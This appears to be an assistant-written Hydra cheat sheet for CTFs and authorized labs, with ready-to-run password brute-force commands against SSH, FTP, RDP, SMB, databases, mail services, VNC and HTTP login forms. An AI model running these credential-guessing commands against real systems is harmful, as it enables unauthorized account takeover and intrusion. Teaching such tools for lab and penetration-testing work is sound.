For **CTFs / authorized lab environments**, here’s a practical Hydra cheat sheet covering the services you’ll commonly encounter.

## Hydra basics

```bash
hydra -l USER -P passwords.txt SERVICE://TARGET
```

Multiple usernames:

```bash
hydra -L users.txt -P passwords.txt SERVICE://TARGET
```

Specific port:

```bash
hydra -L users.txt -P passwords.txt -s PORT SERVICE://TARGET
```

Verbose:

```bash
hydra -V -l USER -P passwords.txt SERVICE://TARGET
```

Stop after first valid credential:

```bash
hydra -f -l USER -P passwords.txt SERVICE://TARGET
```

Useful options:

| Option             | Meaning                             |
| ------------------ | ----------------------------------- |
| `-l user`          | Single username                     |
| `-L users.txt`     | Username list                       |
| `-p pass`          | Single password                     |
| `-P passwords.txt` | Password list                       |
| `-s 2222`          | Custom port                         |
| `-f`               | Stop after first valid login        |
| `-V`               | Show each attempt                   |
| `-vV`              | More verbose                        |
| `-t 4`             | Number of parallel tasks            |
| `-u`               | Try all passwords for each username |
| `-o output.txt`    | Save results                        |

---

# 1. SSH

Default port `22`:

```bash
hydra -l admin -P passwords.txt ssh://10.10.10.10
```

Custom port:

```bash
hydra -l admin -P passwords.txt -s 2222 ssh://10.10.10.10
```

Users + passwords:

```bash
hydra -L users.txt -P passwords.txt ssh://10.10.10.10
```

---

# 2. FTP

```bash
hydra -l admin -P passwords.txt ftp://10.10.10.10
```

Port 2121:

```bash
hydra -l admin -P passwords.txt -s 2121 ftp://10.10.10.10
```

---

# 3. Telnet

```bash
hydra -l admin -P passwords.txt telnet://10.10.10.10
```

Custom port:

```bash
hydra -l admin -P passwords.txt -s 2323 telnet://10.10.10.10
```

---

# 4. SMB

```bash
hydra -l administrator -P passwords.txt smb://10.10.10.10
```

For SMB, first check whether the target actually exposes SMB and what authentication behavior/version it uses.

```bash
nmap -p445 --script smb-protocols 10.10.10.10
```

---

# 5. RDP

```bash
hydra -l administrator -P passwords.txt rdp://10.10.10.10
```

Custom port:

```bash
hydra -l administrator -P passwords.txt -s 3389 rdp://10.10.10.10
```

For RDP labs, be aware that account lockout and Network Level Authentication can affect results.

---

# 6. MySQL

```bash
hydra -l root -P passwords.txt mysql://10.10.10.10
```

Custom port:

```bash
hydra -l root -P passwords.txt -s 3307 mysql://10.10.10.10
```

---

# 7. PostgreSQL

```bash
hydra -l postgres -P passwords.txt postgres://10.10.10.10
```

---

# 8. MSSQL

```bash
hydra -l sa -P passwords.txt mssql://10.10.10.10
```

---

# 9. VNC

```bash
hydra -P passwords.txt vnc://10.10.10.10
```

VNC commonly doesn't use a normal username/password pair, so `-l` generally isn't needed.

---

# 10. SMTP

```bash
hydra -l user@example.com -P passwords.txt smtp://10.10.10.10
```

For a nonstandard SMTP port:

```bash
hydra -l user@example.com -P passwords.txt -s 587 smtp://10.10.10.10
```

---

# 11. POP3

```bash
hydra -l user@example.com -P passwords.txt pop3://10.10.10.10
```

---

# 12. IMAP

```bash
hydra -l user@example.com -P passwords.txt imap://10.10.10.10
```

---

# 13. HTTP Basic Auth

If a page uses HTTP Basic Authentication:

```bash
hydra -l admin -P passwords.txt http-get://10.10.10.10/
```

For a specific path:

```bash
hydra -l admin -P passwords.txt http-get://10.10.10.10/admin/
```

HTTPS:

```bash
hydra -l admin -P passwords.txt https-get://10.10.10.10/admin/
```

---

# 14. HTTP POST Login

This is the one you'll use frequently in web CTFs.

General syntax:

```bash
hydra -l USER -P passwords.txt TARGET http-post-form "PATH:POST_DATA:FAILURE_STRING"
```

Example:

```bash
hydra -l admin -P passwords.txt 10.10.10.10 \
http-post-form "/login:username=^USER^&password=^PASS^:Invalid credentials"
```

Here:

```text
/login
```

is the endpoint,

```text
username=^USER^&password=^PASS^
```

is the POST body,

and:

```text
Invalid credentials
```

is the response text indicating failure.

### Username + password lists

```bash
hydra -L users.txt -P passwords.txt 10.10.10.10 \
http-post-form "/login:username=^USER^&password=^PASS^:Invalid credentials"
```

### HTTPS

```bash
hydra -L users.txt -P passwords.txt 10.10.10.10 \
https-post-form "/login:username=^USER^&password=^PASS^:Invalid credentials"
```

---

# 15. HTTP POST with multiple parameters

For example:

```http
POST /login HTTP/1.1

username=admin&password=test&role=user
```

Hydra:

```bash
hydra -l admin -P passwords.txt 10.10.10.10 \
http-post-form "/login:username=^USER^&password=^PASS^&role=user:Login failed"
```

---

# 16. HTTP login with success condition

Instead of identifying a failure string, you can sometimes identify a successful response.

Example:

```bash
hydra -l admin -P passwords.txt 10.10.10.10 \
http-post-form "/login:user=^USER^&pass=^PASS^:S=Welcome"
```

`S=` means the condition indicates **success**.

---

# 17. HTTP form with cookies

Some login forms require a cookie.

Example:

```bash
hydra -l admin -P passwords.txt 10.10.10.10 \
http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid"
```

If the application requires more complicated state, CSRF tokens, changing cookies, CAPTCHA, etc., Hydra may not be the right tool. In those cases, Burp + a custom script is usually easier.

---

# 18. LDAP

Depending on your Hydra build/module:

```bash
hydra -l admin -P passwords.txt ldap://10.10.10.10
```

---

# 19. SNMP

SNMP isn't normally a username/password brute-force target in the same way as SSH. For community strings, tools such as `onesixtyone` are generally more appropriate:

```bash
onesixtyone -c community.txt 10.10.10.10
```

---

# 20. SOCKS / proxy situations

Hydra can also operate through some proxy configurations, but for CTFs it's usually simpler to establish your tunnel first and point Hydra at the reachable target.

---

## Find available Hydra modules

This is extremely useful because Hydra's exact module names can vary by version:

```bash
hydra -U
```

Specific module:

```bash
hydra -U ssh
```

List installed protocols:

```bash
hydra -h
```

You can also check:

```bash
hydra -h | grep -i http
```

---

# Quick CTF reference

| Service     | Hydra syntax          |
| ----------- | --------------------- |
| SSH         | `ssh://TARGET`        |
| FTP         | `ftp://TARGET`        |
| Telnet      | `telnet://TARGET`     |
| SMB         | `smb://TARGET`        |
| RDP         | `rdp://TARGET`        |
| MySQL       | `mysql://TARGET`      |
| PostgreSQL  | `postgres://TARGET`   |
| MSSQL       | `mssql://TARGET`      |
| VNC         | `vnc://TARGET`        |
| SMTP        | `smtp://TARGET`       |
| POP3        | `pop3://TARGET`       |
| IMAP        | `imap://TARGET`       |
| HTTP Basic  | `http-get://TARGET/`  |
| HTTPS Basic | `https-get://TARGET/` |
| HTTP form   | `http-post-form`      |
| HTTPS form  | `https-post-form`     |

### The pattern worth memorizing

For network services:

```bash
hydra -l USER -P WORDLIST SERVICE://TARGET
```

For web forms:

```bash
hydra -l USER -P WORDLIST TARGET \
http-post-form "PATH:PARAMETERS:FAILURE"
```

For example:

```bash
hydra -l admin -P rockyou.txt 10.10.10.10 \
http-post-form "/login:username=^USER^&password=^PASS^:Invalid username or password"
```

**CTF tip:** don't immediately brute-force. First use `nmap -sV`, inspect the service, and for HTTP capture a legitimate login request in Burp. The exact parameter names, path, cookies, and failure/success condition are what make or break a Hydra command.

